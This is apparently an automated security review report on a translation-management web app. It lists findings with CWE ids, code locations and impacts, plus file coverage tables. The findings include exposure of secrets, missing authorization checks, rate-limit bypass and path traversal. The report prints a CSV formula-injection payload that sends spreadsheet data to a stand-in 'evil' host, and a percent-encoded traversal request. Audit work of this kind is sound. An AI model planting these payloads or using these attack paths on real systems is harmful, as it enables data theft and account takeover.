# Sunfire Review

- **Repository:** E:\Project\TND\localization-pro
- **Scope:** the whole repository (working tree at e86c5f610044)
- **Run:** 20261218-103727-2f3cb7, 2026-12-18T10:37:27.057Z
- Strategy: depth (depth v3). Coverage (declared): quick pass read 17 of 143 files in scope, as declared by the agent (16 in full, 1 in part; 3178 of 16875 lines); 126 not read.
- Depth review: 85 file(s) by 22 sub-agent(s); 85 reviewed; 54 moved from one sub-agent to another.
- **Findings:** 0 critical, 6 high, 4 medium, 6 low

Findings come from reading the code, without running it. Each one is a hypothesis to confirm.

## Findings

### 1. HIGH: Full user records (password hash, 2FA secret, tokens) of commit authors exposed in project read in `backend/src/database/dao/ProjectDao.js:156`

- **CWE:** [CWE-200](https://cwe.mitre.org/data/definitions/200.html) CWE-200: Exposure of Sensitive Information to an Unauthorized Actor
- **Source:** `req.params.projectId (read by any project member or project API key)`
- **Sink:** `include: [{ model: import_models.Commit, as: "commits", include: [{ model: import_models.User, as: "author" }] }]`
- **Why:** findProjectById (line 150-175) eager-loads every commit with its author User include and no attributes restriction (line 156); the User model has no defaultScope, so each commit.author in the returned project contains the complete user record: password (bcrypt hash), twoFactorSecret (TOTP seed), recoveryCodes, emailVerificationToken, resetPasswordToken, googleId, referralCode. formatProject (104-149) does not sanitize commit.author, and getProjectById (176-179) returns it. The routes then serialize it: GET /api/v1/projects/:projectId does res.json(project) (routes/projects.js:55-57) behind only authenticate + requireProjectMember (any member, incl. translators, and any project API key), and PUT /:projectId/visibility returns updateProjectShare -> getProjectById (routes/projects.js:125-126, ProjectDao.js:339). Contrast: UserDao.parseUser (UserDao.js:60-69) exists precisely to strip these fields but is not applied here.
- **Impact:** Any project member (or holder of a project API key) receives the password hash, TOTP 2FA secret, recovery-code hashes and any pending reset/verification tokens of every user who authored a commit in the project — material for offline password cracking, 2FA bypass and account takeover.

### 2. HIGH: addMember returns the target user's full record (password hash, 2FA secret, tokens) to the inviter in `backend/src/database/dao/ProjectDao.js:536`

- **CWE:** [CWE-200](https://cwe.mitre.org/data/definitions/200.html) CWE-200: Exposure of Sensitive Information to an Unauthorized Actor
- **Source:** `req.body.email (via POST /api/v1/projects/:projectId/team)`
- **Sink:** `user: userToAdd.get({ plain: true })`
- **Why:** addMember (516-563) looks up the target with User.findOne({ where: { email } }) (line 533) and returns userToAdd.get({ plain: true }) — the complete user record with no field exclusion (User model has no defaultScope): password hash, twoFactorSecret, recoveryCodes, emailVerificationToken/Expires, resetPasswordToken/Expires, googleId — both when the user is already a member (line 536, user_exists branch, no state change needed) and when newly added (line 538). The route returns the result verbatim: res.status(result.success ? 200 : 400).json(result) (routes/projects.js:254-255), gated only by isProjectAdmin. UserDao.parseUser (UserDao.js:60-69) strips exactly these fields but is not applied.
- **Impact:** Any project admin (or an API key authenticating as an admin) who submits an arbitrary email receives that user's password hash, TOTP 2FA secret and any pending password-reset token — enabling offline cracking, 2FA bypass and direct account takeover of users who are not even related to the project.

### 3. HIGH: API key scope (permissions readonly/edit/admin) mai enforceato in `backend/src/middleware/auth.js:18`

- **CWE:** [CWE-862](https://cwe.mitre.org/data/definitions/862.html) Missing Authorization
- **Source:** `req.headers["x-api-key-prefix"] + Authorization Bearer`
- **Sink:** `req.apiKey = result.apiKey;`
- **Why:** createApiKey (ProjectDao.js:812) salva un campo permissions (ENUM readonly/edit/admin) presentato come controllo di scope della chiave, ma nesuno lo legge: resolveAuthUser imposta req.apiKey senza verificare permissions, requireProjectMember controlla solo req.apiKey.projectId, e nessuna route write controlla req.apiKey.permissions. Una chiave "readonly" autentica come il creator con pieni diritti: puo' scrivere traduzioni, commit, branch e — se il creator e' admin — eliminare il progetto (isProjectAdmin guarda req.user.id, cioe' il creator).
- **Impact:** Una API key destinata a sola lettura (es. data a un agent/CI) puo' eseguire qualsiasi operazione di scrittura/distruzione concessa al creator della chiave.

### 4. HIGH: Missing authorization: API key project scope not enforced on MCP project tools in `backend/src/routes/mcp.js:26`

- **CWE:** [CWE-862](https://cwe.mitre.org/data/definitions/862.html) CWE-862: Missing Authorization
- **Source:** `API key credentials (X-Api-Key-Prefix + Authorization: Bearer) on POST /api/v1/mcp — a key created for one specific project (ProjectDao.createApiKey stores projectId + permissions)`
- **Sink:** `if (!project.team || !project.team[user.id]) throw new Error(`Access denied to project '${projectId}'.`);`
- **Why:** handle (mcp.js:402-415) authenticates with authenticateOptional; for API-key callers resolveAuthUser (middleware/auth.js:16-19) sets req.user to the key's CREATOR (ProjectDao.validateAndGetApiKey returns apiKey.createdBy, ProjectDao.js:844) and req.apiKey, but createMcpServer(req.user) at mcp.js:415 drops req.apiKey. Every project tool then authorizes only through getAccessibleProject (mcp.js:23-28), which checks the creator's team membership and never compares the key's projectId with the requested projectId — while the REST sibling requireProjectMember enforces exactly that check (middleware/auth.js:65-66: 403 'API key does not belong to this project'). Confirmed consequence: a key issued for project A is accepted by get_project, get_project_locales, get_translations, set_translation, add_term, list_branches, get_branch_terms, list_commits, get_term_history, create_branch and commit_branch for ANY project where the creator is a team member; the write tools are gated only by the creator's role (canWriteTranslation/canWriteBranch/assertBranchWritable, mcp.js:194-196, 221-223, 362-364, 387-389), not by the key's scope or permissions.
- **Impact:** The holder of a project-scoped API key (e.g. an external CI integration, or anyone the key secret leaked to) can read and write every project of the key's creator via the MCP endpoint, bypassing the per-project scoping that the REST API enforces for the same credential.

### 5. HIGH: Branch protection bypass (missing authorization gate) in `backend/src/routes/projects.js:205`

- **CWE:** [CWE-862](https://cwe.mitre.org/data/definitions/862.html) Missing Authorization
- **Source:** `req.params.langCode / req.body (translation value)`
- **Sink:** `router.put("/:projectId/terms/:termId/translations/:langCode", import_auth.authenticate, import_auth.requireProjectMember, import_auth.requireWriteAccess(currentBranch, (req) => req.params.langCode), async (req, res, next) => {`
- **Why:** Questa route di scrittura traduzione ha requireWriteAccess ma NON requireBranchNotProtected, che tutte le route sister di scrittura (POST /terms, PUT /terms/bulk, PUT/DELETE /terms/:termId, PUT /terms/:termId/context) hanno. Il DAO updateTranslation (ProjectDao.js:459) scrive branch.workingTerms senza controllare isProtected. Conseguenza: admin/editor di un progetto possono modificare le traduzioni di un branch protetto (es. main) via PUT /terms/:termId/translations/:langCode, aggirando la protection che le altre route e l'MCP (assertBranchWritable in mcp.js) applicano.
- **Impact:** Un editor/admin (o un translator su un branch contrib protetto dall'admin) scrive su branch protetti nonostante la protection, vanificando il controllo anti-modifica accidentale/dannosa su main/prod.

### 6. HIGH: Branch protection bypass (missing authorization gate) in `backend/src/routes/projects.js:213`

- **CWE:** [CWE-862](https://cwe.mitre.org/data/definitions/862.html) Missing Authorization
- **Source:** `req.body (termKey, langCode, translation)`
- **Sink:** `router.put("/:projectId/translations/upsert", import_auth.authenticate, import_auth.requireProjectMember, import_auth.requireWriteAccess(currentBranch, (req) => req.body.langCode), async (req, res, next) => {`
- **Why:** Stessa mancanza della route a linea 205: requireWriteAccess presente ma requireBranchNotProtected assente, mentre le route sister di scrittura ce l'hanno. Il DAO upsertTranslation (ProjectDao.js:472) non controlla isProtected. Un admin/editor puo' creare/aggiornare traduzioni sul branch corrente anche se protetto.
- **Impact:** Scrittura su branch protetti via REST aggirando la protection (stesso impatto della finding sulla route :langCode).

### 7. MEDIUM: Rate limit bypass via X-Forwarded-For spoofing (trust proxy enabled) in `backend/src/middleware/auth.js:140`

- **CWE:** [CWE-307](https://cwe.mitre.org/data/definitions/307.html) CWE-307: Improper Restriction of Excessive Authentication Attempts
- **Source:** `req.ip (derived from client-supplied X-Forwarded-For when trust proxy is enabled)`
- **Sink:** `const key = `${req.ip}:${req.path}`;`
- **Why:** rateLimit keys its in-memory attempt counters by req.ip (line 140). app.js:49-51 sets app.set("trust proxy", 1) whenever NODE_ENV=production, so Express derives req.ip from the X-Forwarded-For request header instead of the socket address. A client that reaches the app directly, or through a proxy that does not replace client-supplied X-Forwarded-For values, can send a different header value on every request and get a fresh counter each time, defeating the per-IP limits applied to /auth/login (20/min), /auth/register, /auth/forgot-password, /auth/reset-password and the 2FA routes (routes/auth.js:70,125,145,165; routes/users.js:77-100). The spoofability depends on deployment topology (direct exposure vs a sanitizing reverse proxy), which the repository cannot show.
- **Impact:** An attacker can bypass the brute-force rate limits on authentication endpoints by rotating the X-Forwarded-For header, re-enabling online password guessing and 2FA code guessing at full speed.

### 8. MEDIUM: Missing authorization: list_projects returns all of the API key creator's projects with no scope check in `backend/src/routes/mcp.js:114`

- **CWE:** [CWE-862](https://cwe.mitre.org/data/definitions/862.html) CWE-862: Missing Authorization
- **Source:** `API key credentials (X-Api-Key-Prefix + Authorization: Bearer) on POST /api/v1/mcp, tool list_projects — key scoped to one project`
- **Sink:** `async () => toResult(await ProjectDao.getAllProjects(user.id))`
- **Why:** The list_projects tool (mcp.js:110-115) performs no per-project authorization: for session users it returns their own projects, but for API-key callers req.user is the key's creator (ProjectDao.validateAndGetApiKey, ProjectDao.js:844) and the key's projectId scope is never checked — req.apiKey is dropped when handle calls createMcpServer(req.user) (mcp.js:415), unlike the REST sibling requireProjectMember which rejects keys on foreign projects (middleware/auth.js:65-66). ProjectDao.getAllProjects (ProjectDao.js:180-208) returns every project of the creator including team members with their EMAIL addresses (attributes ['id','name','email','avatarInitials'], line 190), pending invitations (with emails) and API key metadata (keyPrefix, permissions; secretHash excluded, line 196).
- **Impact:** A key holder scoped to a single project receives the creator's entire project list across projects, disclosing other users' email addresses (team members and invitees) and API key prefixes that the REST API would never expose to that credential.

### 9. MEDIUM: Rate limit lasco sul tool MCP register (email flood / account spam) in `backend/src/routes/mcp.js:436`

- **CWE:** [CWE-770](https://cwe.mitre.org/data/definitions/770.html) Allocation of Resources Without Limits or Throttling
- **Source:** `richieste MCP anonime (tool register)`
- **Sink:** `router.post("/mcp", authenticateOptional, require("../middleware/auth.js").rateLimit(60, 60e3), handle);`
- **Why:** Il tool pubblico register (mcp.js:56) chiama UserDao.registerUser + sendVerificationEmail, ma l'unico throttle e' quello dell'endpoint MCP (60 req/min/IP), mentre la route REST sorella POST /api/v1/auth/register (auth.js:125) ha rateLimit(5, 60e3). Un client puo' creare 60 account/min per IP via MCP e far inviare 60 email di verifica/min a indirizzi arbitrari (in prod il mailer e' attivo).
- **Impact:** Spam di email di verifica verso vittime (email bombing) e creazione massiva di account, 12x oltre il limite della route REST equivalente.

### 10. MEDIUM: CSV formula injection in `stores/ProjectStore.js:658`

- **CWE:** [CWE-1236](https://cwe.mitre.org/data/definitions/1236.html) Improper Neutralization of Formula Elements in a CSV File
- **Source:** `term.text (term key of workingTerms, settable by project members via addTerm line 338, updateTermText line 375, or importTranslations lines 702/757)`
- **Sink:** `const row = [term.text];`
- **Why:** exportTranslations builds CSV rows at lines 655-670. Translation values are neutralized against formula injection (line 662: if (/^[=+\-@]/.test(value)) value = "'" + value, with the comment at line 661 stating this intent), but the first column, the term key term.text, is pushed raw at line 658 with no formula neutralization and no quoting. term.text is member-controlled: addTerm (lines 323-338) and updateTermText (lines 369-380) accept any non-empty string from Admin/Editor members with no character restriction, and importTranslations creates terms with file-supplied keys (lines 702, 757). A malicious Editor/Admin plants a key such as =HYPERLINK("http://evil/?d="&A1) or a DDE formula; any member who exports the branch to CSV (line 672 downloadFile) and opens it in Excel/LibreOffice executes the formula in the victim's spreadsheet. Severity medium: the path is fully confirmed in code and the impact is bounded to the exporting user's machine (formula execution, data exfiltration via WEBSERVICE/HYPERLINK, or DDE command execution after the application's confirmation prompt), not server compromise.
- **Impact:** A project member with term-write rights can make any other member who exports translations to CSV and opens the file in a spreadsheet application execute attacker-chosen formulas on their machine, e.g. exfiltrate spreadsheet data to an external URL or run DDE commands after the user confirms the prompt.

### 11. LOW: Hard-coded session signing secret in `backend/app.js:111`

- **CWE:** [CWE-798](https://cwe.mitre.org/data/definitions/798.html) Use of Hard-coded Credentials
- **Source:** `sessionSecret = "a-very-insecure-dev-secret-do-not-use-in-prod" (hard-coded fallback when SESSION_SECRET is unset)`
- **Sink:** `sessionSecret = "a-very-insecure-dev-secret-do-not-use-in-prod";`
- **Why:** When process.env.SESSION_SECRET is missing and NODE_ENV is not exactly "production", app.js falls back to a constant published in the repository (line 111) and uses it as the express-session `secret` (line 143), i.e. the key that signs the connect.sid session cookie. Production refuses to start without SESSION_SECRET (lines 107-109), so the only gate is NODE_ENV: any deployment started without NODE_ENV=production (plain `node app.js`, a staging/demo host) signs session cookies with a secret anyone can read from the repo; backend/.env.example likewise ships SESSION_SECRET=change-me. Gate named, severity lowered per the rules.
- **Impact:** On any internet-reachable deployment running without NODE_ENV=production and without SESSION_SECRET, an attacker who knows the public fallback secret can produce correctly-signed session cookies, defeating the cookie's integrity protection and enabling session hijacking when combined with any way to learn or fixate a victim's session ID.

### 12. LOW: Membership check skipped on typing broadcast in `backend/src/config/WebSocketServer.js:109`

- **CWE:** [CWE-862](https://cwe.mitre.org/data/definitions/862.html) Missing Authorization
- **Source:** `WebSocket message data.payload (client_typing_start / client_typing_stop, lines 97-111)`
- **Sink:** `broadcastTypingEvent(userId, payload, data.type === "client_typing_start");`
- **Why:** The membership check for typing events runs only inside 'if (payload && payload.projectId)' (line 101); a message whose payload has no projectId skips it entirely and still reaches broadcastTypingEvent (line 109). Inside broadcastTypingEvent the recipient filter is 'client.viewing?.projectId === payload.projectId && client.viewing?.branchName === payload.branchName' (line 143): with payload = {} both sides are undefined, so every connected client whose viewing is null (i.e. all idle users) matches and receives the message at line 145. The ticket auth at upgrade (lines 53-65) only authenticates the sender, it does not authorize this broadcast.
- **Impact:** Any authenticated user can broadcast spoofed 'user typing' events to all connected users who are not viewing a branch, bypassing the project-membership check that the projectId path enforces.

### 13. LOW: Client-controlled display name in typing broadcast in `backend/src/config/WebSocketServer.js:139`

- **CWE:** [CWE-290](https://cwe.mitre.org/data/definitions/290.html) Authentication Bypass by Spoofing
- **Source:** `WebSocket message data.payload.userName (client-controlled)`
- **Sink:** `userName: payload.userName,`
- **Why:** broadcastTypingEvent builds the message with userId taken from the authenticated connection (line 138) but userName taken verbatim from the client-supplied payload (line 139) and sends it to every client viewing the same project/branch (lines 142-146). Even on the membership-checked path, any project member can set userName to any string (e.g. another member's or the admin's name), so recipients see a typing indicator attributed to a name the sender chose; the server never binds userName to the authenticated user's profile.
- **Impact:** A project member can impersonate another user's display name in typing indicators shown to all viewers of the branch (spoofed presence/phishing pretext), while the real userId in the message does not match the shown name.

### 14. LOW: Official self project identified by non-unique name: name-squatting/impersonation in the public marketplace in `backend/src/database/ensureSelfProject.js:40`

- **CWE:** [CWE-345](https://cwe.mitre.org/data/definitions/345.html) CWE-345: Insufficient Verification of Data Authenticity
- **Source:** `req.body.name via POST /api/v1/projects (any authenticated user)`
- **Sink:** `const existing = await models.Project.findOne({ where: { name: SELF_PROJECT_NAME } });`
- **Why:** ensureSelfProject (run at every backend startup, bin/www.js:78) decides which project is the official "LocalizationPro" self project solely by name lookup (line 40). Project.name has no unique constraint (models/Project.js:42-45) and any authenticated user can create a project with an arbitrary name (routes/projects.js:65-69 -> ProjectDao.createProject, name unchecked). An attacker can therefore register a project named "LocalizationPro": on a fresh database their project is found at line 40 and treated as the official one (returned at line 73 without creating the bot-owned project, and the backfill at lines 44-72 writes the app UI seed terms and commits into the attacker's project); on an existing database the duplicate name still lets the attacker set their project to visibility "public" (PUT /:projectId/visibility, admin of their own project) so it listed in the /explore marketplace (ProjectDao.getPublicProjects lists every visibility="public" project) under the official name with an attacker-controlled description. The bot account itself is sound: random 24-byte password hashed and never stored (line 81), so it is not loginable, and it holds admin only on the self project.
- **Impact:** An attacker can impersonate the official "LocalizationPro" community-translation project in the public marketplace (phishing contributors into translating into the attacker's project) and, on fresh installs, capture the self-project seed/backfill writes intended for the official project.

### 15. LOW: Non-atomic consumption of one-time recovery codes in `backend/src/helpers/totp.js:88`

- **CWE:** [CWE-367](https://cwe.mitre.org/data/definitions/367.html) Time-of-check Time-of-use (TOCTOU) Race Condition
- **Source:** `code parameter of verifyTwoFactor (user-supplied recovery code at login, auth.js:87)`
- **Sink:** `user.recoveryCodes = JSON.stringify(hashes);`
- **Why:** verifyTwoFactor consumes a recovery code by mutating only the in-memory user object (hashes.splice at line 87, reassignment at line 88) and returning "recovery"; persistence is deferred to the caller, which loads the user row first and saves afterwards (UserDao.verifyLoginTwoFactor, UserDao.js:399-401: findByPk, verifyTwoFactor, then user.save()). Two concurrent login requests carrying the same recovery code both read the same pre-consumption row, both match the hash and both save, so the one-time code is accepted twice; there is no atomic consume (e.g. a conditional UPDATE matching the hash). The TOTP window (+/-1 step, line 52) and the 32-bit recovery-code entropy (line 69) were checked and are not findings: the window is standard clock-drift tolerance and online guessing is gated by the login rate limit (auth.js:70, 20 req/min).
- **Impact:** An attacker who has obtained a victim's recovery code can redeem it concurrently with the victim (or twice in a race): both logins succeed, so the one-time code is spent twice and the victim's own successful login masks the attacker's session.

### 16. LOW: Path traversal: containment guard uses prefix match without trailing separator in `server.cjs:96`

- **CWE:** [CWE-22](https://cwe.mitre.org/data/definitions/22.html) Improper Limitation of a Pathname to a Restricted Directory ('Path Traversal')
- **Source:** `req.url (request path, decodeURIComponent at line 89)`
- **Sink:** `if (!filePath.startsWith(DIST)) {`
- **Why:** Line 89 builds urlPath as decodeURIComponent(new URL(req.url, 'http://localhost').pathname): the WHATWG URL parser normalizes plain dot segments (and %2e variants) but does not treat percent-encoded separators as segment boundaries, so 'GET /..%2fdist-sibling/secret.txt' survives parsing and decodeURIComponent turns %2f into '/', yielding urlPath '/../dist-sibling/secret.txt'. Line 95 path.normalize(path.join(DIST, urlPath)) then resolves to '<root>/dist-sibling/secret.txt', outside DIST, yet the line 96 guard passes because startsWith(DIST) lacks the trailing path separator: any sibling directory whose name begins with 'dist' string-matches the prefix. The identical unseparated prefix check guards mdFile at line 104 (Accept: text/markdown branch), same root cause. Exploitation requires a sibling directory of dist/ whose name starts with 'dist' and holds readable files; none exists in this repository, and the Docker image copies only dist/ and server.cjs (Dockerfile.js:36-37), so the impact is conditional on the deployment.
- **Impact:** An unauthenticated attacker can read any file inside a sibling directory of dist/ whose name begins with 'dist' (e.g. dist-backup/, dist-old/), bypassing the intended static-root containment; no such sibling is present in this repo or the Docker image, so exposure depends on the deployment layout.

## Coverage of the quick pass (declared)

The main agent reviewed the files in scope with Vibe's own tools (read_file, grep, bash), which the Sunfire Review server cannot see. These counts are what the agent declared it read (`scan_record`), plus any lines the plugin's `repo_read` returned; they are not measured.

- Read in full: 16
- Read in part: 1
- Not read: 126
- Lines read: 3178 of 16875

| File | Lines | Hints | Quick pass | Lines read | Findings |
| --- | --- | --- | --- | --- | --- |
| `backend/app.js` | 201 | 41 | read in full | all | 0 |
| `backend/src/config/WebSocketServer.js` | 190 | 16 | read in full | all | 0 |
| `backend/src/database/dao/UserDao.js` | 403 | 40 | read in full | all | 0 |
| `backend/src/helpers/mailer.js` | 96 | 3 | read in full | all | 0 |
| `backend/src/helpers/totp.js` | 95 | 23 | read in full | all | 0 |
| `backend/src/middleware/auth.js` | 153 | 32 | read in full | all | 1 |
| `backend/src/routes/ai.js` | 62 | 12 | read in full | all | 0 |
| `backend/src/routes/auth.js` | 218 | 55 | read in full | all | 0 |
| `backend/src/routes/index.js` | 108 | 29 | read in full | all | 0 |
| `backend/src/routes/mcp.js` | 440 | 28 | read in full | all | 1 |
| `backend/src/routes/oauth.js` | 135 | 53 | read in full | all | 0 |
| `backend/src/routes/projects.js` | 384 | 97 | read in full | all | 2 |
| `backend/src/routes/public.js` | 63 | 15 | read in full | all | 0 |
| `backend/src/routes/support.js` | 172 | 28 | read in full | all | 0 |
| `backend/src/routes/users.js` | 161 | 39 | read in full | all | 0 |
| `server.cjs` | 134 | 9 | read in full | all | 1 |
| `backend/src/database/dao/ProjectDao.js` | 914 | 58 | read in part | 285-330, 455-500, 800-870 | 1 |
| `.env.example` | 6 | 0 | not read |  | 0 |
| `.github/workflows/smoke-mcp.yml` | 36 | 0 | not read |  | 0 |
| `.github/workflows/uptime.yml` | 30 | 0 | not read |  | 0 |
| `.nvmrc` | 1 | 0 | not read |  | 0 |
| `agentPrompt.js` | 16 | 5 | not read |  | 0 |
| `ApiClient.js` | 500 | 26 | not read |  | 0 |
| `App.jsx` | 254 | 18 | not read |  | 0 |
| `backend/.env.example` | 48 | 0 | not read |  | 0 |
| `backend/.nvmrc` | 1 | 0 | not read |  | 0 |
| `backend/bin/www.js` | 79 | 4 | not read |  | 0 |
| `backend/Dockerfile.js` | 53 | 0 | not read |  | 0 |
| `backend/openapi.json` | 2 | 0 | not read |  | 0 |
| `backend/package.json` | 45 | 0 | not read |  | 0 |
| `backend/scripts/gen-openapi.js` | 75 | 16 | not read |  | 0 |
| `backend/scripts/link-support-ticket.js` | 34 | 7 | not read |  | 0 |
| `backend/scripts/test-chatgpt.cjs` | 59 | 32 | not read |  | 0 |
| `backend/src/config/passport.js` | 68 | 3 | not read |  | 0 |
| `backend/src/constants.js` | 116 | 1 | not read |  | 0 |
| `backend/src/database/config/config.js` | 34 | 7 | not read |  | 0 |
| `backend/src/database/config/config.json` | 17 | 0 | not read |  | 0 |
| `backend/src/database/dao/SupportDao.js` | 21 | 3 | not read |  | 0 |
| `backend/src/database/ensureSelfProject.js` | 104 | 11 | not read |  | 0 |
| `backend/src/database/migrations/20240101000000-initial-schema-setup.js` | 125 | 28 | not read |  | 0 |
| `backend/src/database/migrations/20240722000000-add-reset-password-fields-to-users.js` | 63 | 10 | not read |  | 0 |
| `backend/src/database/migrations/20240723120000-add-isProtected-to-branches.js` | 34 | 4 | not read |  | 0 |
| `backend/src/database/migrations/20261216000000-add-community-and-referral-fields.js` | 36 | 13 | not read |  | 0 |
| `backend/src/database/migrations/20261216120000-add-description-to-projects.js` | 15 | 4 | not read |  | 0 |
| `backend/src/database/migrations/20261216140000-add-contribBranch-to-teammemberships.js` | 16 | 4 | not read |  | 0 |
| `backend/src/database/migrations/20261216150000-add-contributorId-to-branches.js` | 18 | 6 | not read |  | 0 |
| `backend/src/database/migrations/20261217000000-add-email-verification-to-users.js` | 32 | 13 | not read |  | 0 |
| `backend/src/database/migrations/20261218000000-create-support-tickets.js` | 28 | 6 | not read |  | 0 |
| `backend/src/database/migrations/20261219000000-add-2fa-to-users.js` | 20 | 9 | not read |  | 0 |
| `backend/src/database/models/ApiKey.js` | 77 | 1 | not read |  | 0 |
| `backend/src/database/models/Branch.js` | 72 | 0 | not read |  | 0 |
| `backend/src/database/models/Comment.js` | 65 | 1 | not read |  | 0 |
| `backend/src/database/models/Commit.js` | 62 | 1 | not read |  | 0 |
| `backend/src/database/models/index.js` | 79 | 4 | not read |  | 0 |
| `backend/src/database/models/Invitation.js` | 73 | 0 | not read |  | 0 |
| `backend/src/database/models/Notification.js` | 58 | 0 | not read |  | 0 |
| `backend/src/database/models/Project.js` | 77 | 0 | not read |  | 0 |
| `backend/src/database/models/SupportTicket.js` | 17 | 0 | not read |  | 0 |
| `backend/src/database/models/TeamMembership.js` | 61 | 0 | not read |  | 0 |
| `backend/src/database/models/User.js` | 146 | 11 | not read |  | 0 |
| `backend/src/database/seeders/20240101000001-initial-seed-data.js` | 46 | 7 | not read |  | 0 |
| `backend/src/database/Sequelize.js` | 48 | 2 | not read |  | 0 |
| `backend/src/helpers/logger.js` | 85 | 0 | not read |  | 0 |
| `backend/swaggerConfig.js` | 263 | 13 | not read |  | 0 |
| `components/AgentPromptCard.jsx` | 33 | 0 | not read |  | 0 |
| `components/AiActionsDialog.jsx` | 153 | 2 | not read |  | 0 |
| `components/ApiCodeSnippets.jsx` | 342 | 52 | not read |  | 0 |
| `components/ApiExamplePanel.jsx` | 62 | 3 | not read |  | 0 |
| `components/ApiKeysManagerDialog.jsx` | 230 | 10 | not read |  | 0 |
| `components/ApiSpecModal.jsx` | 244 | 9 | not read |  | 0 |
| `components/apiSpecUtils.js` | 42 | 0 | not read |  | 0 |
| `components/ApiTryOutView.jsx` | 311 | 20 | not read |  | 0 |
| `components/BranchManagerDialog.jsx` | 299 | 0 | not read |  | 0 |
| `components/BranchSelector.jsx` | 88 | 0 | not read |  | 0 |
| `components/CommentSection.jsx` | 265 | 16 | not read |  | 0 |
| `components/CommitDetailDialog.jsx` | 211 | 4 | not read |  | 0 |
| `components/CommitDialog.jsx` | 126 | 0 | not read |  | 0 |
| `components/ComparePage.jsx` | 59 | 0 | not read |  | 0 |
| `components/ContributePage.jsx` | 121 | 3 | not read |  | 0 |
| `components/CreateProjectDialog.jsx` | 48 | 0 | not read |  | 0 |
| `components/DocsPage.jsx` | 383 | 42 | not read |  | 0 |
| `components/ExplorePage.jsx` | 76 | 0 | not read |  | 0 |
| `components/ForgotPasswordPage.jsx` | 68 | 5 | not read |  | 0 |
| `components/GlobalLoader.jsx` | 29 | 0 | not read |  | 0 |
| `components/Header.jsx` | 230 | 3 | not read |  | 0 |
| `components/HistoryView.jsx` | 71 | 3 | not read |  | 0 |
| `components/HomePage.jsx` | 404 | 16 | not read |  | 0 |
| `components/icons.jsx` | 12 | 0 | not read |  | 0 |
| `components/ImportExportDialog.jsx` | 216 | 0 | not read |  | 0 |
| `components/LanguageSelector.jsx` | 111 | 0 | not read |  | 0 |
| `components/LegalPage.jsx` | 131 | 18 | not read |  | 0 |
| `components/LoginPage.jsx` | 136 | 29 | not read |  | 0 |
| `components/ProfilePage.jsx` | 275 | 18 | not read |  | 0 |
| `components/ProjectCard.jsx` | 102 | 2 | not read |  | 0 |
| `components/ProjectDetailView.jsx` | 80 | 0 | not read |  | 0 |
| `components/ProjectsDashboard.jsx` | 51 | 5 | not read |  | 0 |
| `components/PublicHeader.jsx` | 35 | 5 | not read |  | 0 |
| `components/RegisterPage.jsx` | 112 | 11 | not read |  | 0 |
| `components/ResetPasswordPage.jsx` | 105 | 26 | not read |  | 0 |
| `components/ReviewView.jsx` | 97 | 5 | not read |  | 0 |
| `components/StatsView.jsx` | 139 | 0 | not read |  | 0 |
| `components/SupportDialog.jsx` | 106 | 0 | not read |  | 0 |
| `components/SupportPage.jsx` | 162 | 1 | not read |  | 0 |
| `components/TeamManager.jsx` | 278 | 6 | not read |  | 0 |
| `components/TermList.jsx` | 191 | 3 | not read |  | 0 |
| `components/ThemeSelector.jsx` | 65 | 1 | not read |  | 0 |
| `components/TranslationPanel.jsx` | 176 | 0 | not read |  | 0 |
| `components/TwoFactorDialog.jsx` | 172 | 3 | not read |  | 0 |
| `components/UiLanguageMenuItem.jsx` | 43 | 0 | not read |  | 0 |
| `components/UiLanguageSelect.jsx` | 35 | 0 | not read |  | 0 |
| `components/VerifyEmailPage.jsx` | 42 | 4 | not read |  | 0 |
| `constants.js` | 90 | 0 | not read |  | 0 |
| `Dockerfile.js` | 46 | 0 | not read |  | 0 |
| `index.html` | 31 | 0 | not read |  | 0 |
| `index.jsx` | 28 | 0 | not read |  | 0 |
| `locale/de.json` | 89 | 0 | not read |  | 0 |
| `locale/en.json` | 93 | 0 | not read |  | 0 |
| `locale/es.json` | 89 | 0 | not read |  | 0 |
| `locale/fr.json` | 89 | 0 | not read |  | 0 |
| `locale/index.js` | 18 | 0 | not read |  | 0 |
| `locale/it.json` | 93 | 0 | not read |  | 0 |
| `manifest.json` | 24 | 0 | not read |  | 0 |
| `metadata.json` | 5 | 0 | not read |  | 0 |
| `openapi.json` | 2 | 0 | not read |  | 0 |
| `package.json` | 31 | 0 | not read |  | 0 |
| `plugin/mcp.json` | 23 | 0 | not read |  | 0 |
| `plugin/plugin.json` | 92 | 0 | not read |  | 0 |
| `public/manifest.json` | 16 | 0 | not read |  | 0 |
| `public/sw.js` | 78 | 15 | not read |  | 0 |
| `scripts/gen-client.mjs` | 26 | 10 | not read |  | 0 |
| `server.json` | 17 | 0 | not read |  | 0 |
| `smithery.yaml` | 7 | 0 | not read |  | 0 |
| `stores/AuthStore.js` | 178 | 12 | not read |  | 0 |
| `stores/ProjectStore.js` | 1099 | 12 | not read |  | 0 |
| `stores/RootStore.js` | 19 | 3 | not read |  | 0 |
| `stores/StoreProvider.jsx` | 18 | 0 | not read |  | 0 |
| `stores/UIStore.js` | 298 | 5 | not read |  | 0 |
| `sw.js` | 73 | 15 | not read |  | 0 |
| `theme.js` | 105 | 0 | not read |  | 0 |
| `types.js` | 16 | 0 | not read |  | 0 |
| `vite.config.js` | 115 | 9 | not read |  | 0 |
| `vscode-extension/extension.js` | 36 | 5 | not read |  | 0 |
| `vscode-extension/package.json` | 20 | 0 | not read |  | 0 |

## Depth review

New sub-agents reviewed these files after the quick pass, starting from its findings.

| File | Why |
| --- | --- |
| `backend/src/routes/projects.js` | 2 quick-pass findings to confirm, deepen or drop |
| `backend/src/middleware/auth.js` | 1 quick-pass finding to confirm, deepen or drop |
| `backend/src/database/dao/ProjectDao.js` | 1 quick-pass finding to confirm, deepen or drop |
| `backend/src/routes/mcp.js` | 1 quick-pass finding to confirm, deepen or drop |
| `server.cjs` | 1 quick-pass finding to confirm, deepen or drop |
| `backend/src/database/ensureSelfProject.js` | flagged suspicious: account di servizio bot con password random: come viene creato e con quali permessi |
| `backend/src/config/WebSocketServer.js` | flagged suspicious: ticket WS monouso e membership check su viewing/typing; userName client-controlled nei broadcast |
| `backend/src/routes/oauth.js` | flagged logic: OAuth authorization-code + PKCE + refresh token grant flow per il connettore ChatGPT: controlla single-use, scadenza, binding redirect_uri e consumption atomica |
| `backend/src/config/passport.js` | flagged logic: serialize/deserializeUser di sessione: quali campi finiscono in req.user |
| `backend/src/routes/public.js` | flagged logic: endpoint pubblici no-login: visibility check su ogni route e branch param non validato |
| `backend/src/routes/support.js` | flagged logic: uso del token bot YouTrack: ownership check dei ticket prima di leggerne commenti |
| `backend/src/helpers/totp.js` | flagged logic: verification TOTP window, entropy recovery code, consumo atomico |
